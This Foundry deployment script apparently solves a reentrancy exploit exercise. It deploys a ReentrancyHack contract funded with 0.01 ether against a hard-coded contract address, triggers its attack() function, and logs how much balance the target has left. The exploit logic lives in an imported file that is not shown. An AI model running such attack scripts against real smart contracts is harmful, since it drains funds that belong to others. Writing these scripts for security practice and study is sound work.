//SPDX-License-Identifier:MIT
pragma solidity ^0.8.20;

import {Script, console} from "forge-std/Script.sol";
import {ReentrancyHack, IReentrancy} from "../src/ReentrancyHack.sol";

contract DeplyReentrancyHack is Script {
    ReentrancyHack public hack;
    address private target = 0x9b1DbB70984e81D7860D3BcdC295a48c4Eb50a9d;

    function run() external {
        vm.startBroadcast();
        hack = new ReentrancyHack{value: 10000000000000000}(target);
        hack.attack();
        vm.stopBroadcast();
        console.log("target balance: ", address(target).balance);
    }
}
